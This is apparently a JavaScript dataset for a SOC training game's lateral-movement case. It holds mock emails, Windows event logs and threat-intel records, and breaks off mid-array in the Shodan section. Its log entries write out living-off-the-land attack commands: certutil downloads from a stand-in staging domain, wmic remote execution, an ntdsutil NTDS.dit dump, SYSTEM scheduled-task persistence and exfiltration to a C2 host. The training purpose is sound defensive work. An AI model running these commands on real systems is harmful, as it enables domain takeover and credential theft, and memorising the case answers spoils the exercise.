/* ==========================================================================
   SENTINEL OS // Case 11 Dataset (INC-2026-11)
   "Lateral Movement & Living-off-the-Land (LotL)" (Hard)
   80 Logs across 4 Hosts (OPS-WKSTN-03, JUMP-HOST-01, FILE-SRV-02, DC-01),
   3 Benign False Leads, certutil/wmic/PsExec/ntdsutil/schtasks Attack Chain,
   Terminal strings & curl -I Data, Malware Sandbox & GeoIP Records
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS) {
    console.error('[case11.js] window.CTIOS is not loaded.');
    return;
  }

  const NETDIAG_SHA256 = '7b2e91f4a0c8d5361e7a2b4c9d0f3e815a6c4b2d8e9f103a7c5b4d2e8f6a1904';

  /* ------------------------------------------------------------------------
     1. Mail Client Dataset (SIEM Escalation + 2 Operational False-Lead Notices)
     ------------------------------------------------------------------------ */
  const emails = [
    {
      id: 'c5-mail-001',
      folder: 'Inbox',
      unread: true,
      escalated: true,
      fromName: 'SOC Tier-2 Escalation',
      fromEmail: 'soc-tier2@meridian-logistics.eu',
      to: 'cti-desk@meridian-logistics.eu',
      cc: 'ir-lead@meridian-logistics.eu',
      subject: '[CRITICAL INC-2026-11] Multi-Host Admin Lateral Movement & DC-01 Service Alert',
      date: '2026-11-29 01:38 UTC',
      dateHeader: 'Sun, 29 Nov 2026 01:38:15 +0000',
      snippet: 'Correlated Windows Event IDs (4624 Type 3, 7045, 4688, 4698) fired across OPS-WKSTN-03, JUMP-HOST-01, FILE-SRV-02, and DC-01...',
      body:
        'CRITICAL ESCALATION — INC-2026-11 (Living-off-the-Land / Lateral Movement)\n\n' +
        'Between 01:00 and 01:35 UTC, Windows Event Collector ingested 80 events across four hosts:\n' +
        '- OPS-WKSTN-03 (10.42.18.31)\n' +
        '- JUMP-HOST-01 (10.42.10.5)\n' +
        '- FILE-SRV-02 (10.42.10.22)\n' +
        '- DC-01 (10.42.0.5)\n\n' +
        'A critical service installation alert (Event ID 7045) fired on DC-01 alongside suspicious administrative activity. Because IT Asset Management and Backup Ops also run Sunday 01:00 UTC maintenance jobs, please use LogViewer Regex filtering, Terminal (`grep -E`, `strings`, `curl -I`), and Intel Graph to reconstruct the true lateral movement path from Patient Zero to DC-01.\n\n' +
        'SOC Tier-2 Shift Lead',
      attachments: [],
      rawSource:
        'Delivered-To: cti-desk@meridian-logistics.eu\n' +
        'Received: from siem-corr01.meridian-logistics.eu (10.42.0.25)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 7F09B421A0\n' +
        '        for <cti-desk@meridian-logistics.eu>; Sun, 29 Nov 2026 01:38:16 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=soc-tier2@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <soc-tier2@meridian-logistics.eu>\n' +
        'From: "SOC Tier-2 Escalation" <soc-tier2@meridian-logistics.eu>\n' +
        'To: cti-desk@meridian-logistics.eu\n' +
        'Subject: [CRITICAL INC-2026-11] Multi-Host Admin Lateral Movement & DC-01 Service Alert\n' +
        'Date: Sun, 29 Nov 2026 01:38:15 +0000\n' +
        'Message-ID: <20261129013815.99A1@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c5-mail-002',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'IT Asset Management',
      fromEmail: 'itam@meridian-logistics.eu',
      to: 'soc-tier2@meridian-logistics.eu',
      cc: 'cti-desk@meridian-logistics.eu',
      subject: 'Routine Sunday 01:00 UTC WMIC Hardware Inventory Sweep (svc-inventory)',
      date: '2026-11-28 21:00 UTC',
      dateHeader: 'Sat, 28 Nov 2026 21:00:04 +0000',
      snippet: 'Reminder: svc-inventory runs read-only WMIC queries (computersystem get / os get) from IT-ADMIN-01 (10.42.10.40)...',
      body:
        'Hi Security Team,\n\n' +
        'Our weekly read-only asset inventory job runs every Sunday at 01:00–01:10 UTC:\n' +
        '- Account: MERIDIAN\\svc-inventory\n' +
        '- Source Host: IT-ADMIN-01 (10.42.10.40)\n' +
        '- Commands: `wmic /node:... computersystem get model,name` and `os get caption`\n\n' +
        'Note: `svc-inventory` NEVER uses `process call create` and NEVER touches `DC-01` ADMIN$ shares.\n\n' +
        'IT Asset Management',
      attachments: [],
      rawSource:
        'Delivered-To: cti-desk@meridian-logistics.eu\n' +
        'Received: from mail-int01.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 2D81C004E2\n' +
        '        for <cti-desk@meridian-logistics.eu>; Sat, 28 Nov 2026 21:00:05 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=itam@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <itam@meridian-logistics.eu>\n' +
        'From: "IT Asset Management" <itam@meridian-logistics.eu>\n' +
        'To: soc-tier2@meridian-logistics.eu\n' +
        'Subject: Routine Sunday 01:00 UTC WMIC Hardware Inventory Sweep (svc-inventory)\n' +
        'Date: Sat, 28 Nov 2026 21:00:04 +0000\n' +
        'Message-ID: <20261128210004.14B8@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c5-mail-003',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'Infrastructure Backup Ops',
      fromEmail: 'it-ops@meridian-logistics.eu',
      to: 'soc-tier2@meridian-logistics.eu',
      cc: 'cti-desk@meridian-logistics.eu',
      subject: 'Scheduled Sunday Backup Window — FILE-SRV-02 (svc-backup)',
      date: '2026-11-28 19:30 UTC',
      dateHeader: 'Sat, 28 Nov 2026 19:30:00 +0000',
      snippet: 'svc-backup runs wbadmin.exe & schtasks /query on FILE-SRV-02 to backup-vault.meridian-logistics.eu (10.42.99.20)...',
      body:
        'Hello SOC,\n\n' +
        'Authorized Sunday backup window on FILE-SRV-02 (01:05–01:15 UTC):\n' +
        '- Account: MERIDIAN\\svc-backup\n' +
        '- Processes: `wbadmin.exe start backup`, `schtasks.exe /query /tn MeridianFileBackup`\n' +
        '- Target Vault: backup-vault.meridian-logistics.eu (10.42.99.20)\n\n' +
        'Infrastructure Backup Ops',
      attachments: [],
      rawSource:
        'Delivered-To: cti-desk@meridian-logistics.eu\n' +
        'Received: from mail-int01.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 1E44A902B1\n' +
        '        for <cti-desk@meridian-logistics.eu>; Sat, 28 Nov 2026 19:30:01 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=it-ops@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <it-ops@meridian-logistics.eu>\n' +
        'From: "Infrastructure Backup Ops" <it-ops@meridian-logistics.eu>\n' +
        'To: soc-tier2@meridian-logistics.eu\n' +
        'Subject: Scheduled Sunday Backup Window — FILE-SRV-02 (svc-backup)\n' +
        'Date: Sat, 28 Nov 2026 19:30:00 +0000\n' +
        'Message-ID: <20261128193000.33C2@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    }
  ];

  /* ------------------------------------------------------------------------
     2. SIEM / EDR / Windows Event Telemetry (80 Events across 4 Hosts)
        Heavy Noise + 3 False Leads + Full LotL Lateral Movement Chain
     ------------------------------------------------------------------------ */
  const keyEvents = [
    // False Lead #1: Routine WMIC inventory sweep (01:02–01:04)
    {
      id: 'EVT-5004',
      timestamp: '2026-11-29 01:02:11.120',
      host: 'FILE-SRV-02',
      eventType: 'Process',
      source: 'wmic.exe',
      details: 'EID 4688 [svc-inventory] wmic.exe /node:FILE-SRV-02 computersystem get model,name (from 10.42.10.40)',
      payload: { event_id: 'EVT-5004', win_event_id: 4688, host: 'FILE-SRV-02', user: 'MERIDIAN\\svc-inventory', src_ip: '10.42.10.40', process_name: 'wmic.exe', command_line: 'wmic.exe /node:FILE-SRV-02 computersystem get model,name' }
    },
    {
      id: 'EVT-5007',
      timestamp: '2026-11-29 01:03:04.510',
      host: 'OPS-WKSTN-03',
      eventType: 'Process',
      source: 'wmic.exe',
      details: 'EID 4688 [svc-inventory] wmic.exe /node:OPS-WKSTN-03 os get caption (from 10.42.10.40)',
      payload: { event_id: 'EVT-5007', win_event_id: 4688, host: 'OPS-WKSTN-03', user: 'MERIDIAN\\svc-inventory', src_ip: '10.42.10.40', process_name: 'wmic.exe', command_line: 'wmic.exe /node:OPS-WKSTN-03 os get caption' }
    },
    // False Lead #2: Routine scheduled backup on FILE-SRV-02 (01:08)
    {
      id: 'EVT-5015',
      timestamp: '2026-11-29 01:08:02.310',
      host: 'FILE-SRV-02',
      eventType: 'Process',
      source: 'schtasks.exe',
      details: 'EID 4688 [svc-backup] schtasks.exe /query /tn MeridianFileBackup',
      payload: { event_id: 'EVT-5015', win_event_id: 4688, host: 'FILE-SRV-02', user: 'MERIDIAN\\svc-backup', process_name: 'schtasks.exe', command_line: 'schtasks.exe /query /tn MeridianFileBackup' }
    },
    {
      id: 'EVT-5016',
      timestamp: '2026-11-29 01:08:15.882',
      host: 'FILE-SRV-02',
      eventType: 'Network',
      source: 'wbadmin.exe',
      details: 'TCP 10.42.10.22:50914 -> 10.42.99.20:445 (backup-vault.meridian-logistics.eu, 184 MB)',
      payload: { event_id: 'EVT-5016', host: 'FILE-SRV-02', user: 'MERIDIAN\\svc-backup', dst_ip: '10.42.99.20', dst_hostname: 'backup-vault.meridian-logistics.eu', dst_port: 445, bytes_sent: 192937984 }
    },
    // STAGE 1: Initial Access & LotL Discovery on Patient Zero (OPS-WKSTN-03)
    {
      id: 'EVT-5028',
      timestamp: '2026-11-29 01:14:12.405',
      host: 'OPS-WKSTN-03',
      eventType: 'Process',
      source: 'cmd.exe',
      details: 'EID 4688 Parent: mshta.exe -> cmd.exe /c whoami /all && nltest /dclist:meridian.local && net group "Domain Admins" /domain',
      payload: { event_id: 'EVT-5028', win_event_id: 4688, host: 'OPS-WKSTN-03', host_ip: '10.42.18.31', user: 'MERIDIAN\\r.novak', process_name: 'cmd.exe', pid: 6214, parent_process: 'mshta.exe', command_line: 'cmd.exe /c whoami /all && nltest /dclist:meridian.local && net group "Domain Admins" /domain' }
    },
    {
      id: 'EVT-5031',
      timestamp: '2026-11-29 01:15:04.119',
      host: 'OPS-WKSTN-03',
      eventType: 'Process',
      source: 'certutil.exe',
      details: 'EID 4688 Parent: cmd.exe -> certutil.exe -urlcache -split -f https://dl-sysupdate.org/bin/netdiag.dll C:\\Users\\Public\\netdiag.dll',
      payload: {
        event_id: 'EVT-5031',
        win_event_id: 4688,
        host: 'OPS-WKSTN-03',
        host_ip: '10.42.18.31',
        user: 'MERIDIAN\\r.novak',
        process_name: 'certutil.exe',
        pid: 6308,
        parent_process: 'cmd.exe',
        command_line: 'certutil.exe -urlcache -split -f https://dl-sysupdate.org/bin/netdiag.dll C:\\Users\\Public\\netdiag.dll',
        dropped_file: 'C:\\Users\\Public\\netdiag.dll',
        sha256: NETDIAG_SHA256
      }
    },
    {
      id: 'EVT-5032',
      timestamp: '2026-11-29 01:15:05.004',
      host: 'OPS-WKSTN-03',
      eventType: 'DNS',
      source: 'certutil.exe',
      details: 'Query A dl-sysupdate.org -> 195.133.40.172',
      payload: { event_id: 'EVT-5032', host: 'OPS-WKSTN-03', process_name: 'certutil.exe', query_name: 'dl-sysupdate.org', resolved_ips: ['195.133.40.172'] }
    },
    {
      id: 'EVT-5033',
      timestamp: '2026-11-29 01:15:05.618',
      host: 'OPS-WKSTN-03',
      eventType: 'Network',
      source: 'certutil.exe',
      details: 'TCP 10.42.18.31:52104 -> 195.133.40.172:443 (HTTPS GET /bin/netdiag.dll, 196.4 KB)',
      payload: { event_id: 'EVT-5033', host: 'OPS-WKSTN-03', process_name: 'certutil.exe', src_ip: '10.42.18.31', dst_ip: '195.133.40.172', dst_port: 443, dst_hostname: 'dl-sysupdate.org', url_path: '/bin/netdiag.dll', bytes_recv: 201114 }
    },
    // STAGE 2: Lateral Movement Hop 1 (OPS-WKSTN-03 -> JUMP-HOST-01 via WMIC)
    {
      id: 'EVT-5041',
      timestamp: '2026-11-29 01:18:22.774',
      host: 'OPS-WKSTN-03',
      eventType: 'Process',
      source: 'wmic.exe',
      details: 'EID 4688 [adm.kral] wmic.exe /node:10.42.10.5 /user:MERIDIAN\\adm.kral process call create "cmd.exe /c rundll32 C:\\Users\\Public\\netdiag.dll,Run"',
      payload: {
        event_id: 'EVT-5041',
        win_event_id: 4688,
        host: 'OPS-WKSTN-03',
        host_ip: '10.42.18.31',
        user: 'MERIDIAN\\adm.kral',
        process_name: 'wmic.exe',
        pid: 6480,
        target_host: 'JUMP-HOST-01',
        target_ip: '10.42.10.5',
        command_line: 'wmic.exe /node:10.42.10.5 /user:MERIDIAN\\adm.kral process call create "cmd.exe /c rundll32 C:\\Users\\Public\\netdiag.dll,Run"'
      }
    },
    {
      id: 'EVT-5042',
      timestamp: '2026-11-29 01:18:24.091',
      host: 'JUMP-HOST-01',
      eventType: 'Auth',
      source: 'SecurityLog',
      details: 'EID 4624 Logon Type 3 (Network) user=MERIDIAN\\adm.kral src_ip=10.42.18.31 (OPS-WKSTN-03) auth=NTLM',
      payload: { event_id: 'EVT-5042', win_event_id: 4624, logon_type: 3, host: 'JUMP-HOST-01', host_ip: '10.42.10.5', user: 'MERIDIAN\\adm.kral', src_ip: '10.42.18.31', src_host: 'OPS-WKSTN-03', auth_package: 'NTLM' }
    },
    {
      id: 'EVT-5043',
      timestamp: '2026-11-29 01:18:27.310',
      host: 'JUMP-HOST-01',
      eventType: 'Process',
      source: 'WmiPrvSE.exe',
      details: 'EID 4688 WmiPrvSE.exe spawned cmd.exe -> staged C:\\ProgramData\\psexec.exe via certutil',
      payload: { event_id: 'EVT-5043', win_event_id: 4688, host: 'JUMP-HOST-01', user: 'MERIDIAN\\adm.kral', process_name: 'cmd.exe', parent_process: 'WmiPrvSE.exe', command_line: 'cmd.exe /c certutil -urlcache -f https://dl-sysupdate.org/bin/psexec.exe C:\\ProgramData\\psexec.exe' }
    },
    // STAGE 3: Lateral Movement Hop 2 (JUMP-HOST-01 -> FILE-SRV-02 via ADMIN$)
    {
      id: 'EVT-5052',
      timestamp: '2026-11-29 01:22:10.415',
      host: 'FILE-SRV-02',
      eventType: 'Auth',
      source: 'SecurityLog',
      details: 'EID 4624 Type 3 + EID 5140 Share Access \\\\FILE-SRV-02\\ADMIN$ user=MERIDIAN\\adm.kral src_ip=10.42.10.5 (JUMP-HOST-01)',
      payload: { event_id: 'EVT-5052', win_event_id: 5140, host: 'FILE-SRV-02', user: 'MERIDIAN\\adm.kral', src_ip: '10.42.10.5', src_host: 'JUMP-HOST-01', share_name: '\\\\FILE-SRV-02\\ADMIN$' }
    },
    {
      id: 'EVT-5054',
      timestamp: '2026-11-29 01:22:48.902',
      host: 'FILE-SRV-02',
      eventType: 'Process',
      source: 'makecab.exe',
      details: 'EID 4688 [adm.kral] makecab.exe D:\\Shares\\Executive\\Q4_Contracts.tar C:\\ProgramData\\fs_export.cab',
      payload: { event_id: 'EVT-5054', win_event_id: 4688, host: 'FILE-SRV-02', user: 'MERIDIAN\\adm.kral', process_name: 'makecab.exe', command_line: 'makecab.exe D:\\Shares\\Executive\\Q4_Contracts.tar C:\\ProgramData\\fs_export.cab', output_file: 'C:\\ProgramData\\fs_export.cab' }
    },
    // STAGE 4: Lateral Movement Hop 3 (JUMP-HOST-01 -> DC-01 via ADMIN$ + PsExec Service 7045)
    {
      id: 'EVT-5061',
      timestamp: '2026-11-29 01:25:14.208',
      host: 'DC-01',
      eventType: 'Auth',
      source: 'SecurityLog',
      details: 'EID 4624 Type 3 + EID 5140 Share Access \\\\DC-01\\ADMIN$ user=MERIDIAN\\adm.kral src_ip=10.42.10.5 (JUMP-HOST-01)',
      payload: { event_id: 'EVT-5061', win_event_id: 5140, host: 'DC-01', host_ip: '10.42.0.5', user: 'MERIDIAN\\adm.kral', src_ip: '10.42.10.5', src_host: 'JUMP-HOST-01', share_name: '\\\\DC-01\\ADMIN$' }
    },
    {
      id: 'EVT-5062',
      timestamp: '2026-11-29 01:25:18.604',
      host: 'DC-01',
      eventType: 'Process',
      source: 'ServiceControlManager',
      details: 'EID 7045 New Service Installed: PSEXESVC (%SystemRoot%\\PSEXESVC.exe) by MERIDIAN\\adm.kral',
      payload: { event_id: 'EVT-5062', win_event_id: 7045, host: 'DC-01', host_ip: '10.42.0.5', user: 'MERIDIAN\\adm.kral', service_name: 'PSEXESVC', image_path: '%SystemRoot%\\PSEXESVC.exe', service_type: 'user mode service', start_type: 'demand start' }
    },
    // STAGE 5: Credential Dumping (NTDS.dit) + Scheduled Task Persistence + Exfil from DC-01
    {
      id: 'EVT-5065',
      timestamp: '2026-11-29 01:26:04.881',
      host: 'DC-01',
      eventType: 'Process',
      source: 'ntdsutil.exe',
      details: 'EID 4688 Parent: PSEXESVC.exe -> ntdsutil.exe "ac i ntds" "ifm" "create full C:\\ProgramData\\ntds_bak" q q',
      payload: {
        event_id: 'EVT-5065',
        win_event_id: 4688,
        host: 'DC-01',
        user: 'NT AUTHORITY\\SYSTEM',
        process_name: 'ntdsutil.exe',
        parent_process: 'PSEXESVC.exe',
        command_line: 'ntdsutil.exe "ac i ntds" "ifm" "create full C:\\ProgramData\\ntds_bak" q q',
        target_dir: 'C:\\ProgramData\\ntds_bak'
      }
    },
    {
      id: 'EVT-5068',
      timestamp: '2026-11-29 01:27:19.144',
      host: 'DC-01',
      eventType: 'Process',
      source: 'schtasks.exe',
      details: 'EID 4688 / EID 4698 schtasks.exe /create /tn "SysDiagHealthSync" /tr "rundll32.exe C:\\Users\\Public\\netdiag.dll,Run" /sc onstart /ru SYSTEM /f',
      payload: {
        event_id: 'EVT-5068',
        win_event_id: 4698,
        host: 'DC-01',
        user: 'NT AUTHORITY\\SYSTEM',
        process_name: 'schtasks.exe',
        task_name: 'SysDiagHealthSync',
        command_line: 'schtasks.exe /create /tn "SysDiagHealthSync" /tr "C:\\Windows\\System32\\rundll32.exe C:\\Users\\Public\\netdiag.dll,Run" /sc onstart /ru SYSTEM /f'
      }
    },
    {
      id: 'EVT-5073',
      timestamp: '2026-11-29 01:29:38.510',
      host: 'DC-01',
      eventType: 'DNS',
      source: 'rundll32.exe',
      details: 'Query A sync-telemetry-bg.org -> 185.234.219.55',
      payload: { event_id: 'EVT-5073', host: 'DC-01', process_name: 'rundll32.exe', query_name: 'sync-telemetry-bg.org', resolved_ips: ['185.234.219.55'] }
    },
    {
      id: 'EVT-5074',
      timestamp: '2026-11-29 01:29:40.912',
      host: 'DC-01',
      eventType: 'Network',
      source: 'rundll32.exe',
      details: 'TCP 10.42.0.5:53902 -> 185.234.219.55:443 (HTTPS POST /sync/upload ntds_bak.zip, 12.8 MB sent)',
      payload: {
        event_id: 'EVT-5074',
        host: 'DC-01',
        process_name: 'rundll32.exe',
        src_ip: '10.42.0.5',
        dst_ip: '185.234.219.55',
        dst_port: 443,
        dst_hostname: 'sync-telemetry-bg.org',
        http_method: 'POST',
        url_path: '/sync/upload',
        bytes_sent: 13421772
      }
    }
  ];

  // Generate 61 realistic corporate background noise entries so total = 80 chronological events
  const NOISE_TEMPLATES = [
    { host: 'OPS-WKSTN-03', eventType: 'Process', source: 'svchost.exe', details: 'Windows Event Collector periodic heartbeat (Wecsvc)' },
    { host: 'DC-01', eventType: 'Auth', source: 'SecurityLog', details: 'EID 4624 Type 3 Kerberos TGT renewal for MERIDIAN\\FILE-SRV-02$ (10.42.10.22)' },
    { host: 'FILE-SRV-02', eventType: 'Network', source: 'System', details: 'SMB keepalive 10.42.10.22:445 <-> 10.42.18.14 (routine share poll)' },
    { host: 'JUMP-HOST-01', eventType: 'Process', source: 'MsMpEng.exe', details: 'Windows Defender background real-time scan idle check' },
    { host: 'OPS-WKSTN-03', eventType: 'DNS', source: 'svchost.exe', details: 'Query A download.windowsupdate.com -> 20.190.159.68' },
    { host: 'DC-01', eventType: 'DNS', source: 'dns.exe', details: 'Internal AD SRV lookup _ldap._tcp.dc._msdcs.meridian.local -> 10.42.0.5' },
    { host: 'FILE-SRV-02', eventType: 'Process', source: 'vssvc.exe', details: 'Volume Shadow Copy routine status check (idle)' },
    { host: 'JUMP-HOST-01', eventType: 'Network', source: 'fluent-bit.exe', details: 'TCP 10.42.10.5:50211 -> 10.42.0.25:9200 (SIEM log batch forward)' },
    { host: 'OPS-WKSTN-03', eventType: 'Network', source: 'chrome.exe', details: 'TCP 10.42.18.31:51408 -> 142.250.185.110:443 (Idle workspace keepalive)' },
    { host: 'DC-01', eventType: 'Auth', source: 'SecurityLog', details: 'EID 4624 Type 3 Kerberos service ticket issued for MERIDIAN\\svc-monitor' },
    { host: 'FILE-SRV-02', eventType: 'Process', source: 'TiWorker.exe', details: 'Windows Modules Installer Worker background check' },
    { host: 'OPS-WKSTN-03', eventType: 'Network', source: 'UsoClient.exe', details: 'TCP 10.42.18.31:51882 -> 20.190.159.68:443 (Windows Update check)' }
  ];

  const keyBySlot = new Map(keyEvents.map((ev) => [Number(ev.id.replace('EVT-', '')), ev]));
  const logs = [];

  for (let slot = 5001; slot <= 5080; slot += 1) {
    if (keyBySlot.has(slot)) {
      logs.push(keyBySlot.get(slot));
      continue;
    }
    const tpl = NOISE_TEMPLATES[(slot - 5001) % NOISE_TEMPLATES.length];
    const totalSec = Math.floor(((slot - 5001) / 80) * 2040); // 01:00:00 to 01:34:00
    const mins = String(Math.floor(totalSec / 60)).padStart(2, '0');
    const secs = String(totalSec % 60).padStart(2, '0');
    const ms = String(((slot * 137) % 899) + 100);
    const ts = '2026-11-29 01:' + mins + ':' + secs + '.' + ms;
    const id = 'EVT-' + slot;
    logs.push({
      id: id,
      timestamp: ts,
      host: tpl.host,
      eventType: tpl.eventType,
      source: tpl.source,
      details: tpl.details,
      payload: {
        event_id: id,
        timestamp_utc: ts.replace(' ', 'T') + 'Z',
        host: tpl.host,
        process_name: tpl.source,
        summary: tpl.details
      }
    });
  }

  // Sort chronologically so noise and attack events interleave naturally
  logs.sort((a, b) => a.timestamp.localeCompare(b.timestamp));

  /* ------------------------------------------------------------------------
     3. OSINT Intelligence Records (VT, WHOIS, Shodan, DNS, GeoIP,
        Sandbox, Terminal strings & curl -I HTTP Headers)
     ------------------------------------------------------------------------ */
  const virustotal = {
    [NETDIAG_SHA256]: {
      indicator: NETDIAG_SHA256,
      type: 'DLL (SHA-256)',
      verdict: 'malicious',
      detections: 44,
      totalEngines: 72,
      label: 'Trojan.Win64.LotLLoader.Gen',
      metadata: {
        'File Name': 'netdiag.dll',
        'File Type': 'Win64 DLL (Unsigned)',
        'File Size': '196.4 KB',
        'Exported Function': 'Run',
        'Contacted C2': 'sync-telemetry-bg.org (185.234.219.55)'
      },
      tags: ['dll', 'rundll32', 'lotl-loader', 'lateral-movement'],
      vendors: [
        { engine: 'Microsoft', result: 'Trojan:Win64/LotLLoad.C' },
        { engine: 'CrowdStrike Falcon', result: 'Win/malicious_confidence_100%' },
        { engine: 'ESET-NOD32', result: 'Win64/Agent.LTM' },
        { engine: 'SentinelOne', result: 'Static AI - Malicious DLL' }
      ]
    },
    'dl-sysupdate.org': {
      indicator: 'dl-sysupdate.org',
      type: 'Domain',
      verdict: 'malicious',
      detections: 20,
      totalEngines: 94,
      label: 'LotL Tooling & Certutil Staging Host',
      metadata: { 'Resolved IP': '195.133.40.172', 'Registrar': 'NiceNic International', 'Creation Date': '2026-11-27 (2 days ago)' },
      tags: ['certutil-staging', 'newly-registered', 'malware-host'],
      vendors: [{ engine: 'ESET', result: 'Malware' }, { engine: 'Fortinet', result: 'Malicious' }, { engine: 'BitDefender', result: 'Malware' }]
    },
    '195.133.40.172': {
      indicator: '195.133.40.172',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 19,
      totalEngines: 94,
      label: 'Attacker Payload Staging VPS (Belgrade)',
      metadata: { 'ASN': 'AS209372 (AdriaVPS d.o.o.)', 'Country': 'RS (Serbia · Belgrade)', 'Associated Domain': 'dl-sysupdate.org' },
      tags: ['staging-server', 'lotl-infra', 'malicious'],
      vendors: [{ engine: 'AbuseIPDB', result: 'Malicious (95%)' }, { engine: 'CrowdSec', result: 'Malicious' }, { engine: 'ESET', result: 'Malware' }]
    },
    'sync-telemetry-bg.org': {
      indicator: 'sync-telemetry-bg.org',
      type: 'Domain',
      verdict: 'malicious',
      detections: 22,
      totalEngines: 94,
      label: 'Secondary Exfiltration & NTDS Drop C2',
      metadata: { 'Resolved IP': '185.234.219.55', 'Registrar': 'Porkbun / Privacy Proxy', 'Creation Date': '2026-11-26 (3 days ago)' },
      tags: ['exfil-c2', 'newly-registered', 'ntds-exfil'],
      vendors: [{ engine: 'ESET', result: 'Command and Control' }, { engine: 'Kaspersky', result: 'Malicious C2' }, { engine: 'Sophos', result: 'Malicious' }]
    },
    '185.234.219.55': {
      indicator: '185.234.219.55',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 26,
      totalEngines: 94,
      label: 'Offshore Exfiltration C2 Endpoint (Sofia)',
      metadata: { 'ASN': 'AS202425 (BalkanHost EOOD)', 'Country': 'BG (Bulgaria · Sofia)', 'Associated Domain': 'sync-telemetry-bg.org' },
      tags: ['c2-exfil', 'bulletproof-vps', 'malicious'],
      vendors: [{ engine: 'AbuseIPDB', result: 'Malicious (98%)' }, { engine: 'CrowdSec', result: 'Malicious' }, { engine: 'ESET', result: 'Malware' }]
    },
    '20.190.159.68': {
      indicator: '20.190.159.68',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Microsoft Windows Update',
      metadata: { 'ASN': 'AS8075', 'Country': 'US', 'Hostname': 'download.windowsupdate.com' },
      tags: ['clean', 'microsoft'],
      vendors: [{ engine: 'Microsoft', result: 'Clean' }]
    }
  };

  const whois = {
    'dl-sysupdate.org': {
      query: 'dl-sysupdate.org',
      objectType: 'Domain',
      registrar: 'NiceNic International Group Co., Limited',
      created: '2026-11-27T08:12:00Z (2 days ago)',
      updated: '2026-11-27T08:15:11Z',
      expires: '2027-11-27T08:12:00Z',
      registrantOrg: 'REDACTED FOR PRIVACY',
      registrantCountry: 'RS',
      status: ['clientTransferProhibited'],
      nameServers: ['ns1.adriavps.rs', 'ns2.adriavps.rs'],
      abuseEmail: 'abuse@nicenic.net'
    },
    '195.133.40.172': {
      query: '195.133.40.172',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2024-02-11T00:00:00Z',
      updated: '2026-09-18T00:00:00Z',
      expires: 'N/A',
      registrantOrg: 'AdriaVPS d.o.o. (Belgrade Node)',
      registrantCountry: 'RS',
      asn: 'AS209372',
      cidr: '195.133.40.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.adriavps.rs', 'ns2.adriavps.rs'],
      abuseEmail: 'abuse@adriavps.rs'
    },
    'sync-telemetry-bg.org': {
      query: 'sync-telemetry-bg.org',
      objectType: 'Domain',
      registrar: 'BalkanReg Ltd.',
      created: '2026-11-26T22:01:44Z (3 days ago)',
      updated: '2026-11-26T22:03:19Z',
      expires: '2027-11-26T22:01:44Z',
      registrantOrg: 'WHOIS PRIVACY GUARD',
      registrantCountry: 'BG',
      status: ['clientTransferProhibited'],
      nameServers: ['ns1.balkanhost.bg', 'ns2.balkanhost.bg'],
      abuseEmail: 'abuse@balkanhost.bg'
    },
    '185.234.219.55': {
      query: '185.234.219.55',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2023-07-14T00:00:00Z',
      updated: '2026-10-01T00:00:00Z',
      expires: 'N/A',
      registrantOrg: 'BalkanHost EOOD (Sofia DC1)',
      registrantCountry: 'BG',
      asn: 'AS202425',
      cidr: '185.234.219.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.balkanhost.bg', 'ns2.balkanhost.bg'],
      abuseEmail: 'abuse@balkanhost.bg'
    }
  };

  const shodan = {
    '195.133.40.172': {
      ip: '195.133.40.172',
      asn: 'AS209372',
      org: 'AdriaVPS d.o.o.',
      isp: 'AdriaVPS Belgrade',
      country: 'Serbia (Belgrade)',
      lastSeen: '2026-11-29 00:45 UTC',
      hostnames: ['dl-sysupdate.org'],
      tags: ['vps', 'staging'],
      services: [
        { port: 22, proto: 'tcp', product: 'OpenSSH 8.9p1 Ubuntu', banner: 'SSH-2.0-OpenSSH_8.9p1 Ubuntu' },
        { port: 443, proto: 'tcp', product: 'nginx 1.25.3', banner: 'HTTP/1.1 200 OK\nServer: nginx/1.25.3\nX-Loader-Profile: lotl-stage1\nTLS CN: dl-sysupdate.org' }
      ]
    },
    '185.234.219.55': {
      ip: '185.234.219.55',
      asn: 'AS202425',
      org: 'BalkanHost EOOD',
      isp: 'BalkanHost Sofia',
      country: 'Bulgaria (Sofia)',
      lastSeen: '2026-11-29 01:02 UTC',
      hostnames: ['sync-telemetry-bg.org'],
      tags: ['vps', 'c2-exfil'],
      services: [
